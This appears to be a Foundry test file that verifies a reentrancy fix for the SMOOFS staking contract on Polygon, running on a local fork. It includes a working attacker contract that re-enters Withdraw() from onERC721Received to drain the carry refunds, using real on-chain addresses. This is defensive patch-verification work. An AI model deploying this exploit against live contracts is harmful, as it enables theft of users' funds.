// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SMOOFS staking reentrancy (Polygon, Feb 2024).
//
// The fix (patch/fix.diff) is the one SMOOFS shipped in SMOOFSStakingV2: the contract
// inherits ReentrancyGuardUpgradeable, Withdraw() is nonReentrant, and _removeStake()
// runs before the NFT and the carry are sent. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain implementation's exact compiler settings, immutables carried over; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. It is etched over the implementation behind the
// staking proxy.
//
// Run: _shared/run_poc.sh 2024-02-SMOOFSStaking_exp --match-path test/SMOOFSStaking_patch.sol -vv

interface IStaking {
    function Stake(uint256 _tokenId) external;
    function Withdraw(uint256 _tokenId, bool forceWithTax) external;
    function StakeList(address owner) external view returns (uint256[] memory);
    function TotalStakes() external view returns (uint256);
    function ActiveStakeCount() external view returns (uint256);
    function RewardInfo(uint256 _tokenId) external view returns (uint256);
    function NFTStakeCarryAmount() external view returns (uint256);
    function EarlyUnboundTax() external view returns (uint256);
}

interface INFT {
    function ownerOf(uint256 tokenId) external view returns (address);
    function transferFrom(address from, address to, uint256 tokenId) external;
    function approve(address to, uint256 tokenId) external;
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
}

interface IToken {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

IStaking constant STAKING = IStaking(0x757C2d1Ef0942F7a1B9FC1E618Aea3a6F3441A3C); // ERC1967 proxy
address constant STAKING_IMPL = 0x9D6cb01fB91F8c6616e822Cf90A4b3D8Eb0569c6; // MOOVEStaking (SMOOFSStaking) v1
INFT constant SMOOFS = INFT(0x551eC76C9fbb4F705F6b0114d1B79bb154747D38);
IToken constant MOOVE = IToken(0xdb6dAe4B87Be1289715c08385A6Fc1A3D970B09d);
address constant HISTORICAL_ATTACK_CONTRACT = 0x367120bf791cC03F040E2574AeA0ca7790D3D2E5;
uint256 constant TOKEN_ID = 2062;

/// The DeFiHackLabs attack from test/SMOOFSStaking_exp.sol (testExploit + onERC721Received),
/// moved into its own contract so it can run against both versions.
contract SMOOFSStakingAttacker {
    uint256 private setCount;

    function attack() external {
        SMOOFS.approve(address(STAKING), TOKEN_ID);
        MOOVE.approve(address(STAKING), type(uint256).max);
        STAKING.Stake(TOKEN_ID);
        STAKING.Withdraw(TOKEN_ID, true);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        while (setCount < 9) {
            ++setCount;
            SMOOFS.safeTransferFrom(address(this), address(STAKING), TOKEN_ID);
            STAKING.Withdraw(TOKEN_ID, true);
        }
        return this.onERC721Received.selector;
    }
}

contract SMOOFSStakingPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9d6cb01fb91f8c6616e822cf90a4b3d8eb0569c6.hex";
    bytes4 constant REENTRANT_CALL = bytes4(keccak256("ReentrancyGuardReentrantCall()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 54_056_707);
        vm.label(address(STAKING), "SMOOFSStaking");
        vm.label(STAKING_IMPL, "MOOVEStaking impl");
        vm.label(address(SMOOFS), "Smoofs");
        vm.label(address(MOOVE), "MOOVE");
    }

    function _applyPatch() internal {
        vm.etch(STAKING_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same preparation as testExploit(): the NFT from the historical attack contract and
    /// the historical attacker's MOOVE balance (52,850 MOOVE).
    function _giveNftAndMoove(address to) internal {
        vm.prank(HISTORICAL_ATTACK_CONTRACT);
        SMOOFS.transferFrom(HISTORICAL_ATTACK_CONTRACT, to, TOKEN_ID);
        deal(address(MOOVE), to, MOOVE.balanceOf(HISTORICAL_ATTACK_CONTRACT));
    }

    function _newAttacker() internal returns (SMOOFSStakingAttacker attacker) {
        attacker = new SMOOFSStakingAttacker();
        _giveNftAndMoove(address(attacker));
    }

    /// Control: on the original code ten nested Withdraw() frames each refund the 500 MOOVE carry.
    function test_vulnerable_reentrantWithdrawDrainsCarry() public {
        SMOOFSStakingAttacker attacker = _newAttacker();
        uint256 attackerBefore = MOOVE.balanceOf(address(attacker));
        uint256 stakingBefore = MOOVE.balanceOf(address(STAKING));

        attacker.attack();

        uint256 attackerAfter = MOOVE.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker MOOVE before", attackerBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker MOOVE after", attackerAfter, 18);
        emit log_named_decimal_uint("vulnerable: staking MOOVE lost", stakingBefore - MOOVE.balanceOf(address(STAKING)), 18);
        assertEq(attackerAfter - attackerBefore, 4350 ether, "10 x 500 carry refunds - 500 carry - 150 tax");
        assertEq(stakingBefore - MOOVE.balanceOf(address(STAKING)), 4350 ether, "staking contract drained");
    }

    /// The patched contract: the re-entrant Withdraw() reverts, nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SMOOFSStakingAttacker attacker = _newAttacker();
        uint256 attackerBefore = MOOVE.balanceOf(address(attacker));
        uint256 stakingBefore = MOOVE.balanceOf(address(STAKING));
        uint256 stakesBefore = STAKING.TotalStakes();

        vm.expectRevert(REENTRANT_CALL);
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker MOOVE after", MOOVE.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: staking MOOVE after", MOOVE.balanceOf(address(STAKING)), 18);
        assertEq(MOOVE.balanceOf(address(attacker)), attackerBefore, "attacker gains nothing");
        assertEq(MOOVE.balanceOf(address(STAKING)), stakingBefore, "staking contract keeps its MOOVE");
        assertEq(SMOOFS.ownerOf(TOKEN_ID), address(attacker), "NFT never staked");
        assertEq(STAKING.TotalStakes(), stakesBefore, "no stake left behind");
    }

    /// The patch keeps staking working: an honest user stakes, withdraws early with the tax,
    /// gets the NFT, the carry and the reward back exactly once, and can stake again.
    function test_patched_stakeAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _giveNftAndMoove(alice);
        uint256 carry = STAKING.NFTStakeCarryAmount();
        uint256 tax = STAKING.EarlyUnboundTax();
        uint256 aliceStart = MOOVE.balanceOf(alice);
        uint256 stakingStart = MOOVE.balanceOf(address(STAKING));
        uint256 stakesStart = STAKING.TotalStakes();
        uint256 activeStart = STAKING.ActiveStakeCount();

        vm.startPrank(alice);
        SMOOFS.approve(address(STAKING), TOKEN_ID);
        MOOVE.approve(address(STAKING), type(uint256).max);
        STAKING.Stake(TOKEN_ID);
        assertEq(SMOOFS.ownerOf(TOKEN_ID), address(STAKING), "NFT staked");
        assertEq(MOOVE.balanceOf(alice), aliceStart - carry, "carry pulled");
        assertEq(STAKING.StakeList(alice).length, 1);

        vm.roll(block.number + 100);
        vm.warp(block.timestamp + 200);
        uint256 reward = STAKING.RewardInfo(TOKEN_ID);
        STAKING.Withdraw(TOKEN_ID, true);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: honest reward over 100 blocks", reward, 18);
        assertEq(SMOOFS.ownerOf(TOKEN_ID), alice, "NFT returned");
        assertEq(MOOVE.balanceOf(alice), aliceStart - tax + reward, "carry refunded once, tax and reward applied");
        assertEq(MOOVE.balanceOf(address(STAKING)), stakingStart + tax - reward, "contract pays the carry back once");
        assertEq(STAKING.StakeList(alice).length, 0, "stake removed");
        assertEq(STAKING.TotalStakes(), stakesStart, "stake count restored");
        assertEq(STAKING.ActiveStakeCount(), activeStart, "active count restored");

        // The cleared stake does not block a new one (the lock was released too).
        vm.startPrank(alice);
        SMOOFS.approve(address(STAKING), TOKEN_ID);
        STAKING.Stake(TOKEN_ID);
        vm.stopPrank();
        assertEq(SMOOFS.ownerOf(TOKEN_ID), address(STAKING), "restaked");
        assertEq(STAKING.StakeList(alice).length, 1);
    }
}
